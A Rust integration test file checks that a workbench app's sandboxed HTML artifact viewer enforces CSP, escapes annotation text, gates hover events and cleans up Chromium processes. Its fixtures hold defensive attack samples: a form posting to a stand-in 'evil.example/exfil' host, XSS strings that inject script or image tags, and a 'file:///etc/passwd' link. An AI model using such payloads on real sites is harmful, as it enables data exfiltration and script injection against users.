//! Black-box contracts for `HTML-ARTIFACTS-FULL` (`ART-ROUNDTRIP-HTML` / `VQ1` + `HTML-SANDBOX-UX-1`).
//!
//! Contracts locked in:
//! 1. CSP + `--sage-*` Dark/Light token injection preserves all 6 sandbox invariants without
//!    forcing `color-scheme`, gates hover moves (`SendNow` / `DeferTrailing` / `Ignore`), caps and
//!    escapes mark JSON, and parses structured sandbox selection payloads.
//! 2. Live sandboxed HTML artifact in real Chromium:
//!    - Unstyled dark-text artifact keeps `colorScheme === "normal"` while `--sage-bg` live-switches
//!      between Dark (`#121213`) and Light (`#ffffff`).
//!    - Trailing hover flush delivers `mouseMoved` (`buttons === 0`) when stopping inside 36 ms.
//!    - In-page JS `<form submit>` runs for `stopPropagation()` button clicks, `Enter` in inputs,
//!      and `requestSubmit()`, while an unhandled `<form action="...">` never navigates.
//!    - Unified DOM walker handles `display:none`, `text-transform:uppercase`, and `<br>`; bounded
//!      `MutationObserver` marks late-rendered and `innerHTML`-redrawn content; XSS-like comment
//!      payloads render as text with zero injected elements; full edit/send-once/restart/resolve
//!      roundtrip leaves 0 live servers and 0 Chromium orphans on leave.

use std::fs;
use std::time::{Duration, Instant};

use gpui::{
    AppContext as _, Entity, Modifiers, MouseButton, TestAppContext, VisualTestContext, point, px,
};
use sage_core::artifacts::{ArtifactKind, CreateAnnotationInput, CreateArtifactInput};
use sage_domain::chat::WorkbenchWindowMode as Mode;
use sage_domain::project::ProjectSummary;
use sage_gpui::browser::viewport_hygiene::{
    HOVER_MOVE_INTERVAL_MS, HoverMoveDecision, decide_hover_move,
};
use sage_gpui::browser::{
    MAX_SANDBOX_MARKS, ParsedSandboxSelection, SandboxAnnotationMark, encode_sandbox_marks_json,
    parse_sandbox_selection_payload,
};
use sage_gpui::mermaid::viewers::html::{
    EphemeralHtmlServer, inject_sandbox_csp_with_theme, sage_theme_tokens_css,
    validate_html_artifact,
};
use sage_gpui::runtime::BackendRuntime;
use sage_gpui::shell::WorkbenchView;
use sage_gpui::state::{PendingArtifactFocus, RightPaneLens, WorkbenchState};
use sage_workbench_store::UiTheme;

#[test]
fn html_sandbox_tokens_csp_hover_gate_and_mark_encoding_contracts() {
    let dark = inject_sandbox_csp_with_theme(
        "<html><head></head><body><iframe src='x'></iframe><p>ok</p></body></html>",
        true,
    );
    let light = inject_sandbox_csp_with_theme("<p>ok</p>", false);
    for doc in [&dark, &light] {
        for req in [
            "default-src 'none'",
            "connect-src 'none'",
            "form-action 'none'",
            "frame-src 'none'",
            "--sage-bg:",
            "--sage-surface:",
            "--sage-fg:",
            "--sage-muted:",
            "--sage-border:",
            "--sage-accent:",
            "--sage-success:",
            "--sage-warning:",
            "--sage-danger:",
            "--sage-chart-1:",
            "--sage-chart-6:",
            "--sage-radius:",
            "--sage-font-sans:",
            "--sage-font-mono:",
        ] {
            assert!(doc.contains(req), "missing {req}");
        }
        assert!(!doc.to_ascii_lowercase().contains("<iframe"));
    }
    for dark_mode in [true, false] {
        let css = sage_theme_tokens_css(dark_mode);
        assert!(!css.contains("{color-scheme:") && !css.contains(";color-scheme:"));
    }
    assert!(validate_html_artifact("<a href='file:///etc/passwd'>x</a>").is_err());
    assert!(validate_html_artifact(r"<img src='\\server\share\a.png'>").is_err());
    for (vis, frz, wrk, blk, ms, want) in [
        (true, false, true, false, None, HoverMoveDecision::SendNow),
        (
            true,
            false,
            true,
            false,
            Some(HOVER_MOVE_INTERVAL_MS),
            HoverMoveDecision::SendNow,
        ),
        (
            true,
            false,
            true,
            false,
            Some(HOVER_MOVE_INTERVAL_MS - 1),
            HoverMoveDecision::DeferTrailing,
        ),
        (false, false, true, false, None, HoverMoveDecision::Ignore),
        (true, true, true, false, None, HoverMoveDecision::Ignore),
        (true, false, false, false, None, HoverMoveDecision::Ignore),
        (true, false, true, true, None, HoverMoveDecision::Ignore),
    ] {
        assert_eq!(decide_hover_move(vis, frz, wrk, blk, ms), want);
    }
    let evil = SandboxAnnotationMark {
        id: "m1".into(),
        quote: "a</script><img onerror=1>".into(),
        comment: "x&y\u{2028}z".into(),
        meta: "You · Open · v1".into(),
        occurrence: 1,
    };
    let encoded = encode_sandbox_marks_json(&vec![evil; MAX_SANDBOX_MARKS + 4]);
    assert!(!encoded.contains("</script>") && encoded.contains("\\u003c"));
    assert_eq!(
        serde_json::from_str::<serde_json::Value>(&encoded)
            .unwrap()
            .as_array()
            .unwrap()
            .len(),
        MAX_SANDBOX_MARKS
    );
    assert_eq!(
        parse_sandbox_selection_payload(
            r#"{"text":"Line one\nLine two","quote":"Line one Line two","occurrence":2,"clicked_mark_id":"m1"}"#
        ),
        ParsedSandboxSelection {
            text: "Line one\nLine two".into(),
            quote: "Line one Line two".into(),
            occurrence: 2,
            clicked_mark_id: Some("m1".into()),
        }
    );
}

fn settle(vcx: &mut VisualTestContext) {
    for _ in 0..4 {
        vcx.update(|w, cx| {
            w.simulate_next_frame(cx);
            w.draw(cx).clear(cx);
        });
        vcx.run_until_parked();
    }
}

fn wait_until(
    vcx: &mut VisualTestContext,
    secs: u64,
    label: &str,
    mut f: impl FnMut(&mut VisualTestContext) -> bool,
) {
    let deadline = Instant::now() + Duration::from_secs(secs);
    while !f(vcx) {
        if Instant::now() >= deadline {
            let clip = vcx.read_from_clipboard().and_then(|c| c.text());
            panic!("timed out waiting for {label} (clipboard={clip:?})");
        }
        std::thread::sleep(Duration::from_millis(80));
        settle(vcx);
    }
}

fn click_sel(vcx: &mut VisualTestContext, sel: &'static str) {
    let at = vcx.debug_bounds(sel).expect(sel).center();
    vcx.simulate_click(at, Modifiers::default());
}

fn click_frame(vcx: &mut VisualTestContext, dx: f32, dy: f32) {
    let origin = vcx.debug_bounds("browser-live-frame").unwrap().origin;
    let at = |dx, dy| origin + point(px(dx), px(dy));
    if vcx.debug_bounds("rp-art-sel-comment").is_some() {
        vcx.simulate_click(at(350.0, 20.0), Modifiers::default());
        wait_until(vcx, 5, "selection-popover-dismissed", |v| {
            v.debug_bounds("rp-art-sel-comment").is_none()
        });
    }
    vcx.simulate_click(at(dx, dy), Modifiers::default());
}

fn click_until_drawn(
    vcx: &mut VisualTestContext,
    (dx, dy): (f32, f32),
    label: &str,
    sel: &'static str,
) {
    click_frame(vcx, dx, dy);
    let mut clicked = Instant::now();
    wait_until(vcx, 15, label, |v| {
        let drawn = v.debug_bounds(sel).is_some();
        if !drawn && clicked.elapsed() >= Duration::from_secs(1) {
            click_frame(v, dx, dy);
            clicked = Instant::now();
        }
        drawn
    });
}

fn add_comment_at(vcx: &mut VisualTestContext, dx: f32, dy: f32, label: &str, body: &str) {
    click_until_drawn(vcx, (dx, dy), label, "rp-art-sel-comment");
    click_sel(vcx, "rp-art-sel-comment");
    wait_until(vcx, 15, label, |v| {
        v.debug_bounds("ann-comment-popover").is_some()
    });
    vcx.simulate_input(body);
    vcx.simulate_keystrokes("enter");
}

fn copy_at(vcx: &mut VisualTestContext, dx: f32, dy: f32) -> Option<String> {
    click_frame(vcx, dx, dy);
    settle(vcx);
    vcx.simulate_keystrokes("ctrl-c");
    settle(vcx);
    vcx.read_from_clipboard().and_then(|c| c.text())
}

fn click_menu_copy(vcx: &mut VisualTestContext) {
    let comment = vcx.debug_bounds("rp-art-sel-comment").unwrap();
    vcx.simulate_click(
        point(
            comment.right() + comment.size.width * 1.15 + px(30.0),
            comment.center().y,
        ),
        Modifiers::default(),
    );
    settle(vcx);
}

fn open_dash<'a>(
    cx: &'a mut TestAppContext,
    rt: BackendRuntime,
    proj: &ProjectSummary,
    chat_id: &str,
) -> (Entity<WorkbenchState>, &'a mut VisualTestContext) {
    let state = cx.new(|_| {
        let mut s = WorkbenchState::new(rt);
        s.window_mode = Mode::Agent;
        s.active_project = Some(proj.clone());
        s.active_chat_id = Some(chat_id.to_owned());
        s.sidebar_collapsed = true;
        s.right_pane_open = true;
        s.agent_right_pane_width = Some(576.0);
        s.right_pane_lens = RightPaneLens::Artifacts;
        s.right_pane_tabs = vec![RightPaneLens::Artifacts, RightPaneLens::Files];
        s
    });
    let st_win = state.clone();
    let (_v, vcx) = cx.add_window_view(move |w, cx| WorkbenchView::new(st_win, w, cx));
    let wh = vcx.update(|w, _| w.window_handle());
    vcx.simulate_window_resize(wh, gpui::size(px(1280.0), px(720.0)));
    settle(vcx);
    state.update(vcx, |s, cx| {
        s.open_artifact_in_right_pane(Some(PendingArtifactFocus::Id("dash".into())), cx)
    });
    wait_until(vcx, 20, "browser-live-frame", |v| {
        v.debug_bounds("browser-live-frame").is_some()
    });
    (state, vcx)
}

#[gpui::test]
fn html_artifact_marks_roundtrip_hover_form_submit_and_restart_contracts(cx: &mut TestAppContext) {
    cx.background_executor.allow_parking();
    cx.update(gpui_component::init);
    let base = std::env::temp_dir().join(format!("sage-html-rt-{}", uuid::Uuid::new_v4()));
    let (profile, repo) = (base.join("profile"), base.join("repo"));
    fs::create_dir_all(&profile).unwrap();
    fs::create_dir_all(&repo).unwrap();
    let rt = BackendRuntime::open_in(profile.clone()).unwrap();
    let proj = rt.create_project(&repo).unwrap().project.unwrap();
    let chat_id = rt.create_chat(&proj.id).unwrap();
    let html = concat!(
        "<!doctype html><html><body style='margin:0;font:16px sans-serif;color:#111'>",
        "<span style='display:none'>Target metric</span>",
        "<p style='position:fixed;left:10px;top:8px;margin:0;user-select:all'>Target metric</p>",
        "<p style='position:fixed;left:10px;top:36px;margin:0;user-select:all'>Target metric</p>",
        "<h3 style='position:fixed;left:10px;top:64px;margin:0;text-transform:uppercase;user-select:all'>KPI Total</h3>",
        "<p style='position:fixed;left:10px;top:92px;margin:0;user-select:all'>Line one<br>Line two</p>",
        "<div id='dyn' style='position:fixed;left:10px;top:140px;margin:0'></div>",
        "<form id='f' style='position:fixed;left:10px;top:172px;margin:0'>",
        "<input id='fi' style='width:55px;height:24px' value='1'>",
        "<button id='fb' type='submit' style='height:26px;width:50px'>Go</button></form>",
        "<button id='rq' type='button' style='position:fixed;left:135px;top:172px;height:26px;width:45px'>Req</button>",
        "<p id='out' style='position:fixed;left:190px;top:176px;margin:0;user-select:all'>idle</p>",
        "<form action='https://evil.example/exfil' method='post' style='position:fixed;left:10px;top:208px;margin:0'>",
        "<button type='submit' style='height:26px;width:60px'>Exfil</button></form>",
        "<div id='hv' style='position:fixed;left:10px;top:244px;width:80px;height:28px;background:#ccc'>Hover</div>",
        "<p id='hout' style='position:fixed;left:100px;top:248px;margin:0;user-select:all'>none</p>",
        "<button id='pb' type='button' style='position:fixed;left:10px;top:282px;height:26px;width:60px'>Probe</button>",
        "<p id='pout' style='position:fixed;left:80px;top:286px;margin:0;user-select:all'>p0</p>",
        "<span id='clk' style='position:fixed;left:280px;top:8px;margin:0'>0</span>",
        "<script>",
        "let mode='idle',ticks=0,tipOk=0;const f=document.getElementById('f'),dyn=document.getElementById('dyn'),clk=document.getElementById('clk');",
        "const setDyn=()=>{dyn.innerHTML=\"<p style='margin:0;user-select:all'>Late KPI</p>\";};",
        "setTimeout(setDyn,120);",
        "setInterval(()=>{clk.textContent=String(++ticks);const tip=document.getElementById('sage-mark-tooltip');",
        "if(tip&&tip.style.display==='block'&&tip.textContent.includes('xss-probe'))tipOk++;},15);",
        "document.getElementById('fb').addEventListener('click',e=>{mode='btn-ok';e.stopPropagation();});",
        "document.getElementById('fi').addEventListener('keydown',e=>{if(e.key==='Enter')mode='ent-ok';});",
        "f.addEventListener('submit',e=>{e.preventDefault();document.getElementById('out').textContent=mode;setDyn();});",
        "document.getElementById('rq').addEventListener('click',()=>{mode='req-ok';f.requestSubmit();});",
        "document.getElementById('hv').addEventListener('mousemove',e=>{if(e.buttons===0)document.getElementById('hout').textContent='hover-ok';});",
        "document.getElementById('pb').addEventListener('click',()=>{const cs=getComputedStyle(document.documentElement);",
        "const tip=document.getElementById('sage-mark-tooltip');const xss=document.getElementById('xss-probe')?'bad':'clean';",
        "document.getElementById('pout').textContent=cs.colorScheme+'|'+cs.getPropertyValue('--sage-bg').trim()+'|'+xss+'|'+ticks+'|'+tipOk+'|'+(tip?tip.textContent:'');});",
        "</script></body></html>"
    );
    rt.upsert_chat_artifact(&CreateArtifactInput {
        id: "dash".into(),
        project_id: proj.id.clone(),
        chat_id: chat_id.clone(),
        turn_id: None,
        title: "Metrics Dashboard".into(),
        kind: ArtifactKind::Html,
        language: None,
        summary: String::new(),
        content: html.into(),
        actionable: false,
        now_ms: 1000,
    })
    .unwrap();
    rt.add_artifact_annotation(&CreateAnnotationInput {
        id: "ann-late".into(),
        project_id: proj.id.clone(),
        chat_id: chat_id.clone(),
        artifact_id: "dash".into(),
        version: Some(1),
        quote: "Late KPI".into(),
        anchor: "Selection · v1".into(),
        comment: "Late rendered note".into(),
        now_ms: 1001,
    })
    .unwrap();

    let (focus_sel, edit_sel): (&'static str, &'static str);
    {
        let (state, vcx) = open_dash(cx, rt.clone(), &proj, &chat_id);
        // C1: unstyled dark-text artifact keeps `colorScheme === "normal"`, `--sage-bg` live-switches Dark -> Light -> Dark.
        wait_until(vcx, 15, "c1-dark-tokens", |v| {
            click_frame(v, 35.0, 295.0);
            std::thread::sleep(Duration::from_millis(60));
            copy_at(v, 110.0, 292.0).is_some_and(|t| t.starts_with("normal|#121213|clean|"))
        });
        state.update(vcx, |s, cx| {
            s.theme = UiTheme::Light;
            cx.notify();
        });
        settle(vcx);
        wait_until(vcx, 15, "c1-light-tokens", |v| {
            click_frame(v, 35.0, 295.0);
            std::thread::sleep(Duration::from_millis(60));
            copy_at(v, 110.0, 292.0).is_some_and(|t| t.starts_with("normal|#ffffff|clean|"))
        });
        state.update(vcx, |s, cx| {
            s.theme = UiTheme::Dark;
            cx.notify();
        });
        settle(vcx);

        // C5: immediate move outside `#hv`, then immediate move onto `#hv` inside 36ms window -> trailing flush delivers `hover-ok`.
        wait_until(vcx, 15, "c5-trailing-hover", |v| {
            let o = v.debug_bounds("browser-live-frame").unwrap().origin;
            v.simulate_mouse_move(o + point(px(300.0), px(258.0)), None, Modifiers::default());
            v.simulate_mouse_move(o + point(px(40.0), px(258.0)), None, Modifiers::default());
            std::thread::sleep(Duration::from_millis(90));
            settle(v);
            copy_at(v, 120.0, 255.0).as_deref() == Some("hover-ok")
        });

        // C6: stopPropagation() button click -> btn-ok; Enter in input -> ent-ok; requestSubmit() -> req-ok; unhandled action form -> no nav.
        wait_until(vcx, 15, "c6-stop-prop-click", |v| {
            click_frame(v, 90.0, 184.0);
            std::thread::sleep(Duration::from_millis(60));
            copy_at(v, 210.0, 184.0).as_deref() == Some("btn-ok")
        });
        wait_until(vcx, 15, "c6-enter-submit", |v| {
            click_frame(v, 35.0, 184.0);
            settle(v);
            v.simulate_keystrokes("enter");
            std::thread::sleep(Duration::from_millis(60));
            copy_at(v, 210.0, 184.0).as_deref() == Some("ent-ok")
        });
        wait_until(vcx, 15, "c6-request-submit", |v| {
            click_frame(v, 155.0, 184.0);
            std::thread::sleep(Duration::from_millis(60));
            copy_at(v, 210.0, 184.0).as_deref() == Some("req-ok")
        });
        click_frame(vcx, 35.0, 220.0);
        std::thread::sleep(Duration::from_millis(120));
        assert_eq!(copy_at(vcx, 210.0, 184.0).as_deref(), Some("req-ok"));

        // C3: late-rendered + innerHTML-redrawn `Late KPI` auto-marked by MutationObserver -> click focuses `ann-late`.
        click_until_drawn(
            vcx,
            (35.0, 148.0),
            "c3-late-and-redrawn-mark",
            "ann-focused-card-ann-late",
        );

        // N1: multi-line `<br>` selection preserves `\n` on both popover Copy and Ctrl+C while anchoring the walked quote.
        vcx.write_to_clipboard(gpui::ClipboardItem::new_string("stale".into()));
        click_until_drawn(
            vcx,
            (35.0, 104.0),
            "n1-br-popover-open",
            "rp-art-sel-comment",
        );
        click_menu_copy(vcx);
        wait_until(vcx, 5, "n1-br-popover-copy", |v| {
            v.debug_bounds("rp-art-sel-comment").is_none()
                && v.read_from_clipboard().and_then(|c| c.text()).as_deref()
                    == Some("Line one\nLine two")
        });
        click_frame(vcx, 35.0, 104.0);
        click_frame(vcx, 350.0, 20.0);
        settle(vcx);
        wait_until(vcx, 5, "replaced-selection-gone", |v| {
            v.debug_bounds("rp-art-sel-comment").is_none()
        });
        let until = Instant::now() + Duration::from_secs(1);
        while Instant::now() < until {
            settle(vcx);
            assert!(
                vcx.debug_bounds("rp-art-sel-comment").is_none(),
                "a selection the next click already replaced must not come back"
            );
            std::thread::sleep(Duration::from_millis(10));
        }
        vcx.write_to_clipboard(gpui::ClipboardItem::new_string("stale".into()));
        click_frame(vcx, 35.0, 104.0);
        vcx.simulate_keystrokes("ctrl-c");
        std::thread::sleep(Duration::from_secs(1));
        wait_until(vcx, 5, "copy-right-after-selecting", |v| {
            v.debug_bounds("rp-art-sel-comment").is_some()
                && v.read_from_clipboard().and_then(|c| c.text()).as_deref()
                    == Some("Line one\nLine two")
        });

        let origin = vcx.debug_bounds("browser-live-frame").unwrap().origin;
        let first_line = origin + point(px(35.0), px(16.0));
        let outside = origin + point(px(-40.0), px(16.0));
        vcx.simulate_mouse_down(first_line, MouseButton::Left, Modifiers::default());
        settle(vcx);
        assert!(
            vcx.debug_bounds("rp-art-sel-comment").is_none(),
            "a new press closes the menu of the old selection"
        );
        vcx.simulate_mouse_move(outside, MouseButton::Left, Modifiers::default());
        vcx.simulate_mouse_up(outside, MouseButton::Left, Modifiers::default());
        wait_until(vcx, 5, "menu-after-letting-go-outside", |v| {
            v.debug_bounds("rp-art-sel-comment").is_some()
        });
        click_menu_copy(vcx);
        wait_until(vcx, 5, "copy-after-letting-go-outside", |v| {
            v.read_from_clipboard().and_then(|c| c.text()).as_deref() == Some("Target metric")
        });

        for y in [16.0, 72.0, 104.0] {
            vcx.simulate_click(origin + point(px(35.0), px(y)), Modifiers::default());
            std::thread::sleep(Duration::from_millis(20));
            settle(vcx);
        }
        wait_until(vcx, 5, "menu-after-quick-clicks", |v| {
            v.debug_bounds("rp-art-sel-comment").is_some()
        });
        click_menu_copy(vcx);
        wait_until(vcx, 5, "copy-after-quick-clicks", |v| {
            v.read_from_clipboard().and_then(|c| c.text()).as_deref() == Some("Line one\nLine two")
        });

        // C2: text-transform:uppercase (`KPI Total`) + `<br>` (`Line one Line two`) both save and paint clickable marks.
        for (label, y, want_q) in [
            ("c2-uppercase", 72.0, "KPI Total"),
            ("c2-br", 104.0, "Line one Line two"),
        ] {
            let (l_pop, l_db, l_mk) = (
                format!("{label}-pop"),
                format!("{label}-db"),
                format!("{label}-mark"),
            );
            add_comment_at(vcx, 35.0, y, &l_pop, label);
            let mut id_c2 = String::new();
            wait_until(vcx, 15, &l_db, |_| {
                let anns = rt
                    .read_artifact_with_versions(&proj.id, &chat_id, "dash", None)
                    .unwrap()
                    .annotations;
                if let Some(n) = anns.iter().find(|a| a.comment == label) {
                    assert_eq!(n.quote, want_q);
                    id_c2 = n.id.clone();
                    return true;
                }
                false
            });
            let f_c2: &'static str =
                Box::leak(format!("ann-focused-card-{id_c2}").into_boxed_str());
            click_until_drawn(vcx, (35.0, y), &l_mk, f_c2);
        }

        // C2 (display:none excluded) + occurrence #2 + edit with XSS-like text + live tooltip probe + send-once dedup.
        add_comment_at(vcx, 35.0, 44.0, "sel-occ2", "Occ2");
        let mut id_out = String::new();
        wait_until(vcx, 15, "sqlite-occ2", |_| {
            let anns = rt
                .read_artifact_with_versions(&proj.id, &chat_id, "dash", None)
                .unwrap()
                .annotations;
            if let Some(n) = anns.iter().find(|a| a.comment == "Occ2") {
                assert_eq!(
                    (n.quote.as_str(), n.anchor.as_str()),
                    ("Target metric", "Selection · v1 · #2")
                );
                id_out = n.id.clone();
                return true;
            }
            false
        });
        focus_sel = Box::leak(format!("ann-focused-card-{id_out}").into_boxed_str());
        edit_sel = Box::leak(format!("rp-art-ann-edit-{id_out}").into_boxed_str());
        click_until_drawn(vcx, (35.0, 44.0), "click-occ2-mark", focus_sel);
        state.update(vcx, |s, cx| {
            s.toasts.clear();
            cx.notify();
        });
        settle(vcx);
        click_sel(vcx, edit_sel);
        settle(vcx);
        vcx.simulate_input(" </script><img id='xss-probe' src=x>");
        settle(vcx);
        click_sel(vcx, "ann-edit-save");
        wait_until(vcx, 15, "sqlite-edit-xss", |_| {
            rt.read_artifact_with_versions(&proj.id, &chat_id, "dash", None)
                .unwrap()
                .annotations
                .iter()
                .any(|a| a.id == id_out && a.comment.contains("xss-probe"))
        });
        // Hover edited mark -> tooltip renders raw text safely with zero `#xss-probe` element and
        // stays visible across >= 5 ticking-clock mutations (`tipOk >= 5`, C3) + ticks >= 70.
        wait_until(vcx, 15, "c3-c7-tooltip-and-clock", |v| {
            let o = v.debug_bounds("browser-live-frame").unwrap().origin;
            v.simulate_mouse_move(o + point(px(35.0), px(44.0)), None, Modifiers::default());
            std::thread::sleep(Duration::from_secs(1));
            click_frame(v, 35.0, 295.0);
            std::thread::sleep(Duration::from_millis(60));
            copy_at(v, 110.0, 292.0).is_some_and(|t| {
                let parts: Vec<&str> = t.split('|').collect();
                parts.len() >= 6
                    && parts[2] == "clean"
                    && parts[3].parse::<u32>().unwrap_or(0) >= 70
                    && parts[4].parse::<u32>().unwrap_or(0) >= 5
                    && parts[5].contains("xss-probe")
            })
        });
        // C3: even after >70 clock ticks, triggering an innerHTML redraw via `#rq` still restores `ann-late`.
        click_frame(vcx, 155.0, 184.0);
        std::thread::sleep(Duration::from_millis(140));
        click_until_drawn(
            vcx,
            (35.0, 148.0),
            "c3-post-clock-redraw-mark",
            "ann-focused-card-ann-late",
        );
        for _ in 0..2 {
            click_sel(vcx, "rp-art-ann-send");
            settle(vcx);
            state.update(vcx, |s, cx| {
                s.toasts.clear();
                cx.notify();
            });
            settle(vcx);
        }
        let (has_raw_draft, matching_chips) = state.read_with(vcx, |s, _| {
            let has_raw = s.composer_drafts.contains_key(&chat_id);
            let chips = s
                .context_chips_for(&chat_id)
                .iter()
                .filter(|c| {
                    c.dedupe_key.as_deref() == Some("art-feedback:dash")
                        && c.payload
                            .matches("Review feedback on \"Metrics Dashboard\"")
                            .count()
                            == 1
                })
                .count();
            (has_raw, chips)
        });
        assert!(!has_raw_draft);
        assert_eq!(matching_chips, 1);
        state.update(vcx, |s, cx| s.set_window_mode(Mode::Editor, cx));
        settle(vcx);
        assert_eq!(EphemeralHtmlServer::live_count(), 0);
    }

    // Restart simulation: reopen fresh runtime + view, verify re-hydrated occ #2 & late mark,
    // live resolve removal, and 0 servers + 0 orphan Chromium on leave.
    let rt2 = BackendRuntime::open_in(profile).unwrap();
    let (state2, vcx2) = open_dash(cx, rt2.clone(), &proj, &chat_id);
    wait_until(vcx2, 20, "restart-late-mark", |v| {
        click_frame(v, 35.0, 148.0);
        settle(v);
        v.debug_bounds("ann-focused-card-ann-late").is_some()
    });
    wait_until(vcx2, 20, "restart-occ2-mark", |v| {
        click_frame(v, 35.0, 44.0);
        settle(v);
        v.debug_bounds(focus_sel).is_some()
    });
    let edit_b = vcx2.debug_bounds(edit_sel).unwrap();
    vcx2.simulate_click(
        point(edit_b.origin.x - px(30.0), edit_b.center().y),
        Modifiers::default(),
    );
    wait_until(vcx2, 15, "sqlite-resolve", |_| {
        rt2.read_artifact_with_versions(&proj.id, &chat_id, "dash", None)
            .unwrap()
            .annotations
            .iter()
            .any(|a| a.anchor == "Selection · v1 · #2" && a.resolved)
    });
    click_until_drawn(
        vcx2,
        (35.0, 44.0),
        "resolved-mark-unwrapped",
        "rp-art-sel-comment",
    );
    state2.update(vcx2, |s, cx| s.set_window_mode(Mode::Editor, cx));
    settle(vcx2);
    assert_eq!(EphemeralHtmlServer::live_count(), 0);
    let monitor = sage_resource_monitor::ResourceMonitor::new();
    wait_until(vcx2, 15, "zero-chromium", |_| {
        monitor
            .sample()
            .processes
            .into_iter()
            .filter(|p| p.command.contains("--remote-debugging-pipe"))
            .count()
            == 0
    });
    let _ = fs::remove_dir_all(&base);
}
